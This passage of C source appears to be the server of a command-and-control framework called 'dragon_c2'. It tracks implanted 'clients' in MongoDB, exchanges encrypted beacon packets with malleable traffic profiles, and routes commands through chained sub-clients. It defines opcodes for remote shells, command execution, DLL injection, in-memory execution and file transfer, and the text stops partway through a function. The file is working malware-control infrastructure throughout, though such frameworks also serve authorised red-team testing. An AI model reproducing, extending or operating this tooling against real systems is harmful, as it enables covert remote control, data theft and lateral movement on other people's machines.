#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/select.h>
#include <netinet/in.h>
#include <pthread.h>
#include <openssl/sha.h>
#include <string.h>
#include <arpa/inet.h>
#include <mongoc/mongoc.h>
#include <time.h>
#include <termios.h>
#include <errno.h>
#include <stdatomic.h>
#include <signal.h>
#include <readline/readline.h>
#include <readline/history.h>
#include <sys/stat.h>
#include <fcntl.h>

#include "crypto_dragon.h"
#include "transport.h"
#include "malleable_profile.h"
#include "control_socket.h"
#include "cmd_output.h"
#include "task_queue.h"
#include <sodium.h>

#define MAX 2048
#define MAX_CLIENTS 100
#define ID_LEN 41
#define END_MARKER "__SHELL_END__"
#define MARKER_LEN (sizeof(END_MARKER)-1)
#define SHELL_QUEUE_SIZE 32
#define FILE_CHUNK_SIZE 1900

static malleable_profile_t g_profile;

static uint8_t server_priv[32];

/* =========================================================================
 * Data structures
 * ====================================================================== */

enum PacketOpcode {
    OPCODE_INIT = 0x00,
    OPCODE_BEACON = 0x01,
    OPCODE_EXEC_CMD = 0x02,
    OPCODE_SHELL_START = 0x03,
    OPCODE_DISCONNECT = 0x04,
    OPCODE_SHELL_DATA  = 0x05,
    OPCODE_SHELL_END   = 0x06,
    OPCODE_DLL_INJECT = 0x07,
    OPCODE_START_DLL_TRANSFER = 0x08,
    OPCODE_DLL_CHUNK = 0x09,
    OPCODE_END_DLL_TRANSFER = 0x0A,
    OPCODE_START_LISTENER = 0x0B,
    OPCODE_STOP_LISTENER = 0x0C,
    OPCODE_REG_NEW_CLIENT = 0x0D,
    OPCODE_REQ_LISTENERS  = 0x0E,
    OPCODE_REQ_ROUTES     = 0x0F,
    OPCODE_HANDSHAKE_PUBKEY = 0x10,
    OPCODE_HANDSHAKE_ACK = 0x11,
    OPCODE_CLIENT_ID_ASSIGN = 0x12,
    OPCODE_CLIENT_HANDSHAKE = 0x13,
    OPCODE_FILE_DOWNLOAD_REQ   = 0x14,
    OPCODE_FILE_DOWNLOAD_CHUNK = 0x15,
    OPCODE_FILE_DOWNLOAD_END   = 0x16,
    OPCODE_FILE_UPLOAD_START = 0x17,
    OPCODE_FILE_UPLOAD_CHUNK = 0x18, 
    OPCODE_FILE_UPLOAD_END = 0x19,
    OPCODE_FILE_ACK = 0x1A,
    OPCODE_EXEC_MEM_START = 0x1B,
    OPCODE_EXEC_MEM_CHUNK = 0x1C,
    OPCODE_EXEC_MEM_ARGS  = 0x1D,
    OPCODE_LISTENER_ACK = 0x1E
};

static volatile sig_atomic_t shell_got_sigint = 0;

/* =========================================================================
 * shell_handle_sigint
 *
 * Catches Ctrl+C during shell mode. Sets a flag instead of killing
 * the server process.
 * ====================================================================== */
void shell_handle_sigint(int signo) {
    shell_got_sigint = 1;
}

typedef struct {
    char opCode[6];
    uint16_t payload_size;
    uint8_t target_level;
    char target_id[ID_LEN];
    char payload[1998];
} PACKET_DRAGON;

typedef struct {
    PACKET_DRAGON   pkts[SHELL_QUEUE_SIZE];
    int             head, tail, count;
    pthread_mutex_t mu;
    pthread_cond_t  not_empty;
} ShellQueue;

typedef struct RemoteListener {
    char name[32];
    int port;
    char transport[16];
    malleable_profile_t profile;
    struct RemoteListener *next;
} RemoteListener;

typedef struct {
    char *id;
    char father[ID_LEN];
    char child[ID_LEN];
    transport_t      *trans;
    transport_conn_t *conn;
    struct sockaddr_in address;
    int level;
    char listener_name[32];
    int  listener_port;
    char *status;
    char *test;
    time_t last_beacon;
    _Atomic int in_shell;
    uint8_t key_tx[KEY_LEN];
    uint8_t iv_tx[NONCE_LEN];
    uint8_t ck_tx[KEY_LEN];
    dr_ctr_t tx_ctr;
    uint64_t tx_epoch;
    uint8_t key_rx[KEY_LEN];
    uint8_t iv_rx[NONCE_LEN];
    uint8_t ck_rx[KEY_LEN];
    uint64_t rx_epoch;
    uint64_t last_rx_ctr;
    
    dr_ctr_t shell_ctr64_rx;
    dr_ctr_t shell_ctr64_tx;
    pthread_mutex_t crypto_mu;

    PACKET_DRAGON  shell_pkt;
    volatile int   shell_pkt_ready;
    pthread_mutex_t shell_pkt_mu;
    pthread_cond_t  shell_pkt_cond;
    ShellQueue shell_q;
    /*downloads parts*/
    FILE *xfer_dl_fp;
    char xfer_dl_local[512];
    uint64_t xfer_dl_bytes;
    int xfer_dl_active;

    malleable_profile_t profile;
    int profile_received;
    int beacon_timeout;
    RemoteListener *remote_listeners;
    int is_admin;
    char real_transport[16]; /* actual transport between this node and its parent */
} CLIENT;

CLIENT* clients[MAX_CLIENTS];
pthread_mutex_t clients_collection_mutex = PTHREAD_MUTEX_INITIALIZER;
static pthread_mutex_t g_send_mu = PTHREAD_MUTEX_INITIALIZER;

/* =========================================================================
 * Pending query
 * ====================================================================== */

typedef enum { REQ_LISTENERS, REQ_ROUTES } QueryType;

typedef struct PendingQuery {
    char client_id[ID_LEN];
    QueryType type;
    char *buffer;
    size_t used;
    size_t cap;
    struct PendingQuery *next;
} PendingQuery;

static PendingQuery *pending_head = NULL;
static pthread_mutex_t pending_mutex = PTHREAD_MUTEX_INITIALIZER;

/* =========================================================================
 * DB
 * ====================================================================== */

pthread_mutex_t db_collection_mutex = PTHREAD_MUTEX_INITIALIZER;
const char *uri_string = "mongodb://localhost:27017/";
mongoc_uri_t *uri;
mongoc_client_t *client_db;
bson_error_t error;
mongoc_collection_t *collection;

/* =========================================================================
 * Global listeners struct and functions 
 *
 * ====================================================================== */

typedef struct GlobalListener {
    char name[32];
    int port;
    char transport[16];
    int client_id;
    char client_hex_id[ID_LEN];   /* hex hash of the owning client ("" for server) */
    malleable_profile_t profile;
    struct GlobalListener *next;
} GlobalListener;

GlobalListener *g_all_listeners = NULL;
pthread_mutex_t g_listener_registry_mutex = PTHREAD_MUTEX_INITIALIZER;

void registry_add_listener(const char *name, int port, const char *transport,
                           int client_id, const char *client_hex_id,
                           const malleable_profile_t *prof) {
    pthread_mutex_lock(&g_listener_registry_mutex);

    GlobalListener *gl = malloc(sizeof(GlobalListener));
    snprintf(gl->name, sizeof(gl->name), "%s", name);
    gl->port = port;
    snprintf(gl->transport, sizeof(gl->transport), "%s", transport);
    gl->client_id = client_id;
    if (client_hex_id)
        strncpy(gl->client_hex_id, client_hex_id, ID_LEN - 1);
    else
        gl->client_hex_id[0] = '\0';
    gl->client_hex_id[ID_LEN - 1] = '\0';
    if (prof) gl->profile = *prof;
    else memset(&gl->profile, 0, sizeof(gl->profile));

    gl->next = g_all_listeners;
    g_all_listeners = gl;

    pthread_mutex_unlock(&g_listener_registry_mutex);
}

void registry_remove_listener(const char *name) {
    pthread_mutex_lock(&g_listener_registry_mutex);
    
    GlobalListener **pp = &g_all_listeners;
    while (*pp) {
        if (strcmp((*pp)->name, name) == 0) {
            GlobalListener *del = *pp;
            *pp = del->next;
            free(del);
            pthread_mutex_unlock(&g_listener_registry_mutex);
            return;
        }
        pp = &(*pp)->next;
    }
    
    pthread_mutex_unlock(&g_listener_registry_mutex);
}

void registry_remove_all_for_client(int client_id) {
    pthread_mutex_lock(&g_listener_registry_mutex);
    
    GlobalListener **pp = &g_all_listeners;
    while (*pp) {
        if ((*pp)->client_id == client_id) {
            GlobalListener *del = *pp;
            *pp = del->next;
            free(del);
        } else {
            pp = &(*pp)->next;
        }
    }
    
    pthread_mutex_unlock(&g_listener_registry_mutex);
}

int registry_name_exists(const char *name) {
    pthread_mutex_lock(&g_listener_registry_mutex);

    GlobalListener *gl = g_all_listeners;
    while (gl) {
        if (strcmp(gl->name, name) == 0) {
            pthread_mutex_unlock(&g_listener_registry_mutex);
            return 1;
        }
        gl = gl->next;
    }

    pthread_mutex_unlock(&g_listener_registry_mutex);
    return 0;
}

/* find the transport type of a listener by name */
int registry_get_transport(const char *name, char *out, size_t out_sz) {
    pthread_mutex_lock(&g_listener_registry_mutex);
    GlobalListener *gl = g_all_listeners;
    while (gl) {
        if (strcmp(gl->name, name) == 0) {
            snprintf(out, out_sz, "%s", gl->transport);
            pthread_mutex_unlock(&g_listener_registry_mutex);
            return 1;
        }
        gl = gl->next;
    }
    pthread_mutex_unlock(&g_listener_registry_mutex);
    return 0;
}

void registry_list_all() {
    pthread_mutex_lock(&g_listener_registry_mutex);
    
    cmd_printf("\n=== All Listeners ===\n");
    GlobalListener *gl = g_all_listeners;
    if (!gl) {
        cmd_printf("  (none)\n");
    }
    while (gl) {
        if (gl->client_id == -1)
            cmd_printf("  \"%s\" [%s] port %d (server)\n", gl->name, gl->transport, gl->port);
        else if (gl->client_hex_id[0])
            cmd_printf("  \"%s\" [%s] port %d (client %s)\n", gl->name, gl->transport, gl->port, gl->client_hex_id);
        else
            cmd_printf("  \"%s\" [%s] port %d (client %d)\n", gl->name, gl->transport, gl->port, gl->client_id);
        gl = gl->next;
    }
    cmd_printf("=====================\n\n");
    
    pthread_mutex_unlock(&g_listener_registry_mutex);
}

/* =========================================================================
 * list_clients
 *
 * Prints all connected clients: ID, level, father, status, transport,
 * and IP:port. Locks clients_collection_mutex.
 * ====================================================================== */
void list_clients() {
    pthread_mutex_lock(&clients_collection_mutex);
    cmd_printf("\n[CLIENTS ONLINE]\n");
    for (int i = 0; i < MAX_CLIENTS; ++i) {
        if (clients[i] != NULL && clients[i]->status != NULL && strcmp(clients[i]->status, "active") == 0) {
            cmd_printf("Slot: %d\n", i);
            cmd_printf("  ID: %s\n", clients[i]->id ? clients[i]->id : "N/A");
            cmd_printf("  Father: %s\n", clients[i]->father);
            cmd_printf("  Level: %d\n", clients[i]->level);
            cmd_printf("  Transport: %s\n", clients[i]->real_transport[0] ? clients[i]->real_transport : (clients[i]->trans ? clients[i]->trans->name : "N/A"));
            cmd_printf("  IP: %s\n", inet_ntoa(clients[i]->address.sin_addr));
            cmd_printf("  Port: %d\n", ntohs(clients[i]->address.sin_port));
            cmd_printf("  ListenerPort: %d\n", clients[i]->listener_port);
            cmd_printf("  Admin: %s\n", clients[i]->is_admin ? "true" : "false");
            cmd_printf("  Last Beacon: %ld\n", (long)clients[i]->last_beacon);
            cmd_printf("  Status: %s\n", clients[i]->status);
            cmd_printf("-----------------------------------\n");
        }
    }
    pthread_mutex_unlock(&clients_collection_mutex);
}

/* =========================================================================
 * set_mongodb_connection
 *
 * Connects to MongoDB on localhost:27017. Opens "dragon_c2" database,
 * "clients" collection. Call once at startup.
 * ====================================================================== */
int set_mongodb_connection() {
    mongoc_init();
    uri = mongoc_uri_new_with_error(uri_string, &error);
    if (!uri) {
        fprintf(stderr, "failed to parse URI: %s\nerror: %s\n",
                uri_string, error.message);
        return EXIT_FAILURE;
    }
    client_db = mongoc_client_new_from_uri(uri);
    if (!client_db) return EXIT_FAILURE;
    mongoc_client_set_appname(client_db, "dragon_c2");
    collection = mongoc_client_get_collection(client_db,
                                               "Clients_db",
                                               "Clients_collection");
    if (!collection) {
        perror("Error in collection\n");
        mongoc_client_destroy(client_db);
        mongoc_cleanup();
        return 1;
    }
    return EXIT_SUCCESS;
}

/* =========================================================================
 * destroy_db_connection
 *
 * Frees all MongoDB resources. Call once at shutdown.
 * ====================================================================== */
int destroy_db_connection() {
    pthread_mutex_lock(&db_collection_mutex);
    mongoc_collection_destroy(collection);
    pthread_mutex_unlock(&db_collection_mutex);
    mongoc_uri_destroy(uri);
    mongoc_client_destroy(client_db);
    mongoc_cleanup();
    return EXIT_SUCCESS;
}

/* =========================================================================
 * insert_into_db
 *
 * Inserts a new client into MongoDB. Saves id, father, child, transport,
 * address, level, status. Returns 0 on success, 1 on failure.
 * ====================================================================== */
int insert_into_db(CLIENT *new_client) {
    bson_t *doc = bson_new();
    BSON_APPEND_UTF8(doc, "id", new_client->id);
    BSON_APPEND_UTF8(doc, "father", new_client->father);
    BSON_APPEND_UTF8(doc, "child", new_client->child);
    if (new_client->real_transport[0])
        BSON_APPEND_UTF8(doc, "transport", new_client->real_transport);
    else if (new_client->trans && new_client->trans->name)
        BSON_APPEND_UTF8(doc, "transport", new_client->trans->name);
    bson_t address;
    bson_init(&address);
    char ip[INET_ADDRSTRLEN];
    if (!inet_ntop(AF_INET, &(new_client->address.sin_addr),
                   ip, INET_ADDRSTRLEN)) {
        perror("Error ntop ip\n");
        bson_destroy(doc);
        return 1;
    }
    BSON_APPEND_UTF8(&address, "ip", ip);
    BSON_APPEND_INT32(&address, "port",
                      ntohs(new_client->address.sin_port));
    BSON_APPEND_DOCUMENT(doc, "address", &address);
    BSON_APPEND_INT32(doc, "level", new_client->level);
    BSON_APPEND_BOOL(doc, "is_admin", new_client->is_admin);
    BSON_APPEND_UTF8(doc, "status", new_client->status);
    BSON_APPEND_UTF8(doc, "test", "OLD");
    pthread_mutex_lock(&db_collection_mutex);
    if (!mongoc_collection_insert_one(collection, doc,
                                       NULL, NULL, &error)) {
        perror("Error inserting new client in db\n");
        pthread_mutex_unlock(&db_collection_mutex);
        bson_destroy(doc);
        return 1;
    } else {
        printf("The new client inserted in the db\n");
    }
    pthread_mutex_unlock(&db_collection_mutex);
    bson_destroy(doc);
    return 0;
}

/* =========================================================================
 * get_client_by_id
 *
 * Looks up a client in MongoDB by ID. Returns the BSON document
 * or NULL if not found.
 * ====================================================================== */
const bson_t *get_client_by_id(char *id_client) {
    if (!id_client) return NULL;
    bson_t *query = bson_new();
    BSON_APPEND_UTF8(query, "id", id_client);
    pthread_mutex_lock(&db_collection_mutex);
    mongoc_cursor_t *cursor = mongoc_collection_find_with_opts(
        collection, query, NULL, NULL);
    pthread_mutex_unlock(&db_collection_mutex);
    const bson_t *doc = NULL;
    if (mongoc_cursor_next(cursor, &doc)) {
        bson_destroy(query);
        mongoc_cursor_destroy(cursor);
        return doc;
    } else {
        printf("No client found with id %s\n", id_client);
        bson_destroy(query);
        mongoc_cursor_destroy(cursor);
        return doc;
    }
}

/* =========================================================================
 * get_client_from_document
 *
 * Fills a CLIENT struct from a MongoDB BSON document. Used when a
 * known client reconnects.
 * ====================================================================== */
void get_client_from_document(const bson_t *doc, CLIENT *client) {
    if (!doc) { printf("Document is empty\n"); return; }
    bson_iter_t iter;
    if (bson_iter_init(&iter, doc)) {
        if (bson_iter_find(&iter, "id")) {
            /* strdup: bson_iter_utf8 returns a pointer inside the bson
             * document which becomes dangling once the doc is freed.
             * client->id is heap-allocated, so free the old one first. */
            const char *db_id = bson_iter_utf8(&iter, NULL);
            if (db_id) {
                free(client->id);
                client->id = strdup(db_id);
            }
        }
        if (bson_iter_find(&iter, "father")) {
            const char *val = bson_iter_utf8(&iter, NULL);
            strncpy(client->father, val, ID_LEN - 1);
            client->father[ID_LEN-1] = '\0';
        }
        if (bson_iter_find(&iter, "child")) {
            const char *val = bson_iter_utf8(&iter, NULL);
            strncpy(client->child, val, ID_LEN - 1);
            client->child[ID_LEN-1] = '\0';
        }
        if (bson_iter_find(&iter, "level"))
            client->level = bson_iter_int32(&iter);
        /* status and test: use string literals set by caller after this
         * function returns, so we skip the DB value (it may be stale). */
        if (bson_iter_find(&iter, "is_admin"))
            client->is_admin = bson_iter_bool(&iter) ? 1 : 0;
    } else {
        printf("Bson iter init failed\n");
    }
}

/* =========================================================================
 * Pending query functions
 * ====================================================================== */

 /* =========================================================================
 * create_pending_query
 *
 * Creates a buffer to collect fragmented responses from a client.
 * Used by listlisteners and listroutes commands.
 * ====================================================================== */
static void create_pending_query(const char *client_id, QueryType type) {
    PendingQuery *pq = malloc(sizeof(PendingQuery));
    if (!pq) return;
    strncpy(pq->client_id, client_id, ID_LEN - 1);
    pq->client_id[ID_LEN - 1] = '\0';
    pq->type = type;
    pq->cap  = 4096;
    pq->used = 0;
    pq->buffer = malloc(pq->cap);
    if (!pq->buffer) { free(pq); return; }
    pq->buffer[0] = '\0';
    pq->next = NULL;
    pthread_mutex_lock(&pending_mutex);
    pq->next = pending_head;
    pending_head = pq;
    pthread_mutex_unlock(&pending_mutex);
}

/* =========================================================================
 * find_pending_query
 *
 * Finds a pending query by client ID and type. Returns NULL if not found.
 * ====================================================================== */
static PendingQuery *find_pending_query(const char *client_id,
                                         QueryType type) {
    pthread_mutex_lock(&pending_mutex);
    PendingQuery *cur = pending_head;
    while (cur) {
        if (cur->type == type
            && strcmp(cur->client_id, client_id) == 0) {
            pthread_mutex_unlock(&pending_mutex);
            return cur;
        }
        cur = cur->next;
    }
    pthread_mutex_unlock(&pending_mutex);
    return NULL;
}

/* =========================================================================
 * remove_pending_query
 *
 * Removes and frees a pending query from the list.
 * ====================================================================== */
static void remove_pending_query(PendingQuery *pq) {
    pthread_mutex_lock(&pending_mutex);
    PendingQuery **ind = &pending_head;
    while (*ind) {
        if (*ind == pq) { *ind = pq->next; break; }
        ind = &((*ind)->next);
    }
    pthread_mutex_unlock(&pending_mutex);
    free(pq->buffer);
    free(pq);
}

/* =========================================================================
 * return_client_by_id
 *
 * Finds a CLIENT in the global clients[] array by ID.
 * Returns the pointer or NULL. Locks clients_collection_mutex.
 * ====================================================================== */
CLIENT* return_client_by_id(const char *client_id) {
    CLIENT *result = NULL;
    pthread_mutex_lock(&clients_collection_mutex);
    for (int i = 0; i < MAX_CLIENTS; ++i) {
        if (clients[i] &&
            clients[i]->status &&
            strcmp(clients[i]->status, "active") == 0 &&
            clients[i]->id &&
            strcmp(clients[i]->id, client_id) == 0) {
            result = clients[i];
            break;
        }
    }
    pthread_mutex_unlock(&clients_collection_mutex);
    return result;
}

/* =========================================================================
 * Beacon placeholder
 * ====================================================================== */

#define BEACON_TIMEOUT   120
#define CHECK_INTERVAL    30

static void free_remote_listeners(RemoteListener *head);
void *check_inactive_client(void *args) {
    (void)args;
    while (1) {
        sleep(CHECK_INTERVAL);
        time_t now = time(NULL);

        pthread_mutex_lock(&clients_collection_mutex);
        for (int i = 0; i < MAX_CLIENTS; i++) {
            if (!clients[i] || !clients[i]->status)
                continue;
            if (strcmp(clients[i]->status, "active") != 0) {
                /* cleanup dead clients older than 2*CHECK_INTERVAL */
                if (strcmp(clients[i]->status, "dead") == 0 &&
                    difftime(now, clients[i]->last_beacon) > CHECK_INTERVAL * 2) {
                    free_remote_listeners(clients[i]->remote_listeners);
                    if (clients[i]->id) free(clients[i]->id);
                    if (clients[i]->xfer_dl_fp) fclose(clients[i]->xfer_dl_fp);
                    free(clients[i]);
                    clients[i] = NULL;
                }
                continue;
            }

            double elapsed = difftime(now, clients[i]->last_beacon);
            int timeout = clients[i]->profile_received ? clients[i]->beacon_timeout : BEACON_TIMEOUT;
            if (elapsed > timeout) {
                printf("\n[BEACON] Client %s (level %d) inactive for %.0fs - marked dead\n",
                       clients[i]->id ? clients[i]->id : "?",
                       clients[i]->level, elapsed);
                clients[i]->status = "dead";
                /* push event so the team server knows this session is gone */
                if (clients[i]->id) {
                    char ev[256];
                    snprintf(ev, sizeof(ev), "session_lost:%s", clients[i]->id);
                    ctrl_push_event(ev);
                }
                printf("Dragon: ");
                fflush(stdout);
            }
        }
        pthread_mutex_unlock(&clients_collection_mutex);
    }
    return NULL;
}

/* =========================================================================
 * Packet serialize / deserialize
 * ====================================================================== */

/* =========================================================================
 * serialize_packet
 *
 * Converts a PACKET_DRAGON struct into a flat byte buffer for encryption.
 * Layout: [4B opcode][2B size][2B level][ID][payload]
 * ====================================================================== */
int serialize_packet(PACKET_DRAGON *p, char *buffer) {
    memcpy(buffer, p->opCode, 6);
    uint16_t payload_size_net = htons(p->payload_size);
    memcpy(buffer + 6, &payload_size_net, sizeof(payload_size_net));
    buffer[8] = p->target_level;
    memcpy(buffer + 9, p->target_id, ID_LEN);
    memcpy(buffer + 9 + ID_LEN, p->payload, p->payload_size);
    return 9 + ID_LEN + p->payload_size;
}

/* =========================================================================
 * deserialize_packet
 *
 * Converts a decrypted byte buffer back into a PACKET_DRAGON struct.
 * Inverse of serialize_packet.
 * ====================================================================== */
int deserialize_packet(PACKET_DRAGON *p, char *buffer) {
    memcpy(p->opCode, buffer, 6);
    p->opCode[5] = '\0';  /* ensure opCode is always NUL-terminated */
    uint16_t payload_size_net;
    memcpy(&payload_size_net, buffer + 6, sizeof(payload_size_net));
    p->payload_size = ntohs(payload_size_net);
    p->target_level = buffer[8];
    memcpy(p->target_id, buffer + 9, ID_LEN);
    p->target_id[ID_LEN - 1] = '\0';
    memset(p->payload, 0, sizeof(p->payload));
    if (p->payload_size > sizeof(p->payload) - 1) {
        fprintf(stderr, "[WARN] payload_size %u exceeds buffer, truncating\n",
                p->payload_size);
        p->payload_size = sizeof(p->payload) - 1;
    }
    if (p->payload_size > 0)
        memcpy(p->payload, buffer + 9 + ID_LEN, p->payload_size);
    p->payload[sizeof(p->payload) - 1] = '\0';
    return 0;
}

/* =========================================================================
 * send_packet / receive_packet
 * ====================================================================== */

/* =========================================================================
 * send_packet
 *
 * Encrypts and sends one PACKET_DRAGON. Serializes, encrypts with
 * ChaCha20-Poly1305, sends WIRE_FRAME_SIZE bytes. Counter increments
 * per frame.
 * ====================================================================== */
static int send_packet(transport_conn_t *conn, transport_t *trans,
                        uint8_t key[KEY_LEN],
                        const uint8_t iv[NONCE_LEN],
                        dr_ctr_t *ctr64,
                        uint8_t ck[KEY_LEN],
                        uint64_t *epoch,
                        const PACKET_DRAGON *pkt)
{
    if (!conn || !trans || !pkt) {
        fprintf(stderr, "[send_packet] NULL argument (conn=%p trans=%p pkt=%p)\n",
                (void*)conn, (void*)trans, (void*)pkt);
        return -1;
    }
    uint8_t plain[PLAINTEXT_SIZE] = {0};
    serialize_packet((PACKET_DRAGON *)pkt, (char *)plain);
    uint8_t wire[WIRE_FRAME_SIZE];
    pthread_mutex_lock(&g_send_mu);
    if (dragon_encrypt_frame(key, iv, ctr64, plain, wire) != 0) {
        pthread_mutex_unlock(&g_send_mu);
        return -1;
    }
    size_t sent = 0;
    while (sent < WIRE_FRAME_SIZE) {
        int n = trans->send(conn, wire + sent, WIRE_FRAME_SIZE - sent);
        if (n <= 0) {
            pthread_mutex_unlock(&g_send_mu);
            return -1;
        }
        sent += (size_t)n;
    }
    uint64_t cur = atomic_load(ctr64) - 1;
    uint64_t new_ep = cur / REKEY_INTERVAL;
    while (*epoch < new_ep) {
        dragon_rekey(key, ck);
        (*epoch)++;
    }
    pthread_mutex_unlock(&g_send_mu);
    return 0;
}

/* =========================================================================
 * decrypt_inner_payload_if_needed
 *
 * For sub-clients (level > 1), decrypts the inner encryption layer.
 * The outer layer is already removed by receive_packet. This exposes
 * the actual payload. Applies to: 0x01, 0x02, 0x05, 0x0E, 0x0F, 0x15,
 * 0x16, 0x1A. Returns 0 if ok or not needed, -1 on failure.
 * ====================================================================== */
static int decrypt_inner_payload_if_needed(PACKET_DRAGON *pkt)
{
    if (pkt->target_level <= 1) return 0;
    if (strcmp(pkt->opCode, "0x01") &&
        strcmp(pkt->opCode, "0x02") &&
        strcmp(pkt->opCode, "0x05") &&
        strcmp(pkt->opCode, "0x0E") &&
        strcmp(pkt->opCode, "0x0F") &&
        strcmp(pkt->opCode, "0x1E") &&
        strcmp(pkt->opCode, "0x1A") &&
        strcmp(pkt->opCode, "0x15") &&
        strcmp(pkt->opCode, "0x16"))
        return 0;
    CLIENT *sub = return_client_by_id(pkt->target_id);
    if (!sub) {
        fprintf(stderr, "[WARN] sub %s not found\n", pkt->target_id);
        return -1;
    }
    uint8_t clear[sizeof(pkt->payload)];
    uint16_t clear_len;
    int rc = dragon_decrypt_blob(sub->key_rx, sub->iv_rx,
                                  (uint8_t*)pkt->payload,
                                  pkt->payload_size,
                                  clear, &clear_len);
    if (rc != 0) return -1;
    memcpy(pkt->payload, clear, clear_len);
    pkt->payload_size = clear_len;
    return 0;
}

/* =========================================================================
 * receive_packet
 *
 * Reads FRAME_SIZE bytes, decrypts with ChaCha20-Poly1305, deserializes
 * into a PACKET_DRAGON. Returns 0 on success, -1 on failure.
 * ====================================================================== */
static int receive_packet(transport_conn_t *conn, transport_t *trans,
                          uint8_t key[KEY_LEN],
                          const uint8_t iv[NONCE_LEN],
                          uint8_t ck[KEY_LEN],
                          uint64_t *epoch,
                          uint64_t *last_ctr,
                          PACKET_DRAGON *p)
{
    uint8_t wire[WIRE_FRAME_SIZE];
    size_t received = 0;
    while (received < WIRE_FRAME_SIZE) {
        int n = trans->recv(conn, wire + received, WIRE_FRAME_SIZE - received);
        if (n <= 0) return -1;
        received += (size_t)n;
    }

    uint64_t wire_ctr;
    memcpy(&wire_ctr, wire, CTR_HDR);


    if (*last_ctr != UINT64_MAX && wire_ctr <= *last_ctr) {
        fprintf(stderr, "[REPLAY] counter %lu <= %lu\n",
                (unsigned long)wire_ctr, (unsigned long)*last_ctr);
        return -2;
    }

    uint8_t plain[PLAINTEXT_SIZE];
    if (dragon_decrypt_frame(key, iv, wire, plain, NULL) != 0) {
        fprintf(stderr, "[receive_packet] decrypt failed\n");
        return -1;
    }

    *last_ctr = wire_ctr;

    uint64_t new_ep = wire_ctr / REKEY_INTERVAL;
    while (*epoch < new_ep) {
        dragon_rekey(key, ck);
        (*epoch)++;
    }

    return deserialize_packet(p, (char *)plain);
}

/* =========================================================================
 * Misc helpers
 * ====================================================================== */

/* =========================================================================
* generate_sha1_id
*
* Makes a unique 40-char hex ID from SHA1(text + random salt).
* Output buffer must be at least 41 bytes.
* ====================================================================== */
void generate_sha1_id(char* text, char* output) {
    char input[256];
    char salt[17];
    /* Use libsodium for cryptographically random salt - srand/rand is not
       appropriate for security-sensitive identifiers. */
    uint8_t rand_bytes[8];
    randombytes_buf(rand_bytes, sizeof rand_bytes);
    snprintf(salt, sizeof salt,
             "%02x%02x%02x%02x%02x%02x%02x%02x",
             rand_bytes[0], rand_bytes[1], rand_bytes[2], rand_bytes[3],
             rand_bytes[4], rand_bytes[5], rand_bytes[6], rand_bytes[7]);
    snprintf(input, sizeof(input), "%s_%s", text, salt);
    unsigned char hash[SHA_DIGEST_LENGTH];
    SHA1((unsigned char *)input, strlen(input), hash);
    for (int i = 0; i < SHA_DIGEST_LENGTH; i++)
        sprintf(output + (i * 2), "%02x", hash[i]);
    output[40] = '\0';
}

typedef struct {
    CLIENT *client;
    struct ListeningSocket *listener;
} ConnectionData;

typedef struct ListeningSocket {
    char name[32];
    transport_t *trans;
    int handle;
    int port;
    pthread_t thread;
    int active;
    int occupied;
    int thread_done;  /* set when listener_thread exits while occupied */
    struct ListeningSocket *next;
    CLIENT *client;
    malleable_profile_t profile;
} ListeningSocket;

ListeningSocket *head_listeners = NULL;
pthread_mutex_t list_mutex = PTHREAD_MUTEX_INITIALIZER;

/* =========================================================================
 * Output helpers
 * ====================================================================== */

static void print_filtered_output(const char *buf, size_t len,
                                   int level, CLIENT *sub)
{
    size_t i = 0;
    while (i < len) {
        size_t start = i;
        while (i < len && buf[i] != '\n' && buf[i] != '\r') ++i;
        size_t linelen = i - start;
        if (!memmem(buf + start, linelen, END_MARKER, MARKER_LEN))
            write(STDOUT_FILENO, buf + start, linelen);
        while (i < len && (buf[i] == '\n' || buf[i] == '\r')) {
            if (buf[i] == '\n') write(STDOUT_FILENO, "\n", 1);
            ++i;
        }
    }
}

/* =========================================================================
 * notify_parents_of_new_client
 *
 * Sends 0x0D upstream to tell all parent nodes that a new sub-client
 * joined. Payload: "port|father_id". Triggers route table updates
 * on every node in the chain.
 * ====================================================================== */
void notify_parents_of_new_client(CLIENT *via,
                                   const char* new_client_id,
                                   int level,
                                   const char* father_listener_name,
                                   const char* father_id)
{
    char payload[128];
    snprintf(payload, sizeof(payload), "%s|%s", father_listener_name, father_id);
    PACKET_DRAGON packet = {0};
    strcpy(packet.opCode, "0x0D");
    packet.payload_size = (uint16_t)strlen(payload);
    strncpy(packet.payload, payload, sizeof(packet.payload) - 1);
    packet.target_level = level;
    strncpy(packet.target_id, new_client_id, ID_LEN - 1);
    if (send_packet(via->conn, via->trans, via->key_tx, via->iv_tx, &via->tx_ctr, via->ck_tx, &via->tx_epoch, &packet) != 0)
        printf("Error notify clients for new client\n");
}

/* =========================================================================
 * Client list management
 * ====================================================================== */

/* =========================================================================
 * add_client
 *
 * Adds a CLIENT to the global clients[] array. Also updates the
 * father's child field. Locks clients_collection_mutex.
 * ====================================================================== */
static void free_dead_client_slot(CLIENT *dead) {
    if (!dead) return;
    free_remote_listeners(dead->remote_listeners);
    dead->remote_listeners = NULL;
    if (dead->xfer_dl_fp) { fclose(dead->xfer_dl_fp); dead->xfer_dl_fp = NULL; }
    free(dead->id);
    free(dead);
}

static void add_client(CLIENT *c) {
    pthread_mutex_lock(&clients_collection_mutex);

    /* If a dead entry with the same ID already exists, clean it up first
     * so we don't end up with duplicate entries (e.g., L2 reconnection). */
    if (c->id) {
        for (int j = 0; j < MAX_CLIENTS; ++j) {
            if (clients[j] && clients[j] != c
                && clients[j]->id
                && strcmp(clients[j]->id, c->id) == 0
                && (clients[j]->status == NULL
                    || strcmp(clients[j]->status, "active") != 0)) {
                free_dead_client_slot(clients[j]);
                clients[j] = NULL;
            }
        }
    }

    int i;
    for (i = 0; i < MAX_CLIENTS; ++i) {
        if (clients[i] == NULL) {
            clients[i] = c;
            clients[i]->status = "active";
            break;
        }
        /* reuse any dead slot (regardless of level) */
        if (clients[i]->status == NULL
            || strcmp(clients[i]->status, "active") != 0) {
            free_dead_client_slot(clients[i]);
            clients[i] = c;
            clients[i]->status = "active";
            break;
        }
    }
    pthread_mutex_unlock(&clients_collection_mutex);
    if (i == MAX_CLIENTS) {
        printf("Client list full!\n");
    } else if (c->id) {
        /* push event so the team server knows about the new session */
        char ev[256];
        snprintf(ev, sizeof(ev), "new_session:%s:level=%d", c->id, c->level);
        ctrl_push_event(ev);
    }
}

/* =========================================================================
 * send_req_listeners
 *
 * Sends 0x0E to a client asking for its listener list. Response comes
 * back as fragmented 0x0E packets collected by PendingQuery.
 * ====================================================================== */
static void send_req_listeners(int port, int level,
                                const char *client_id) {
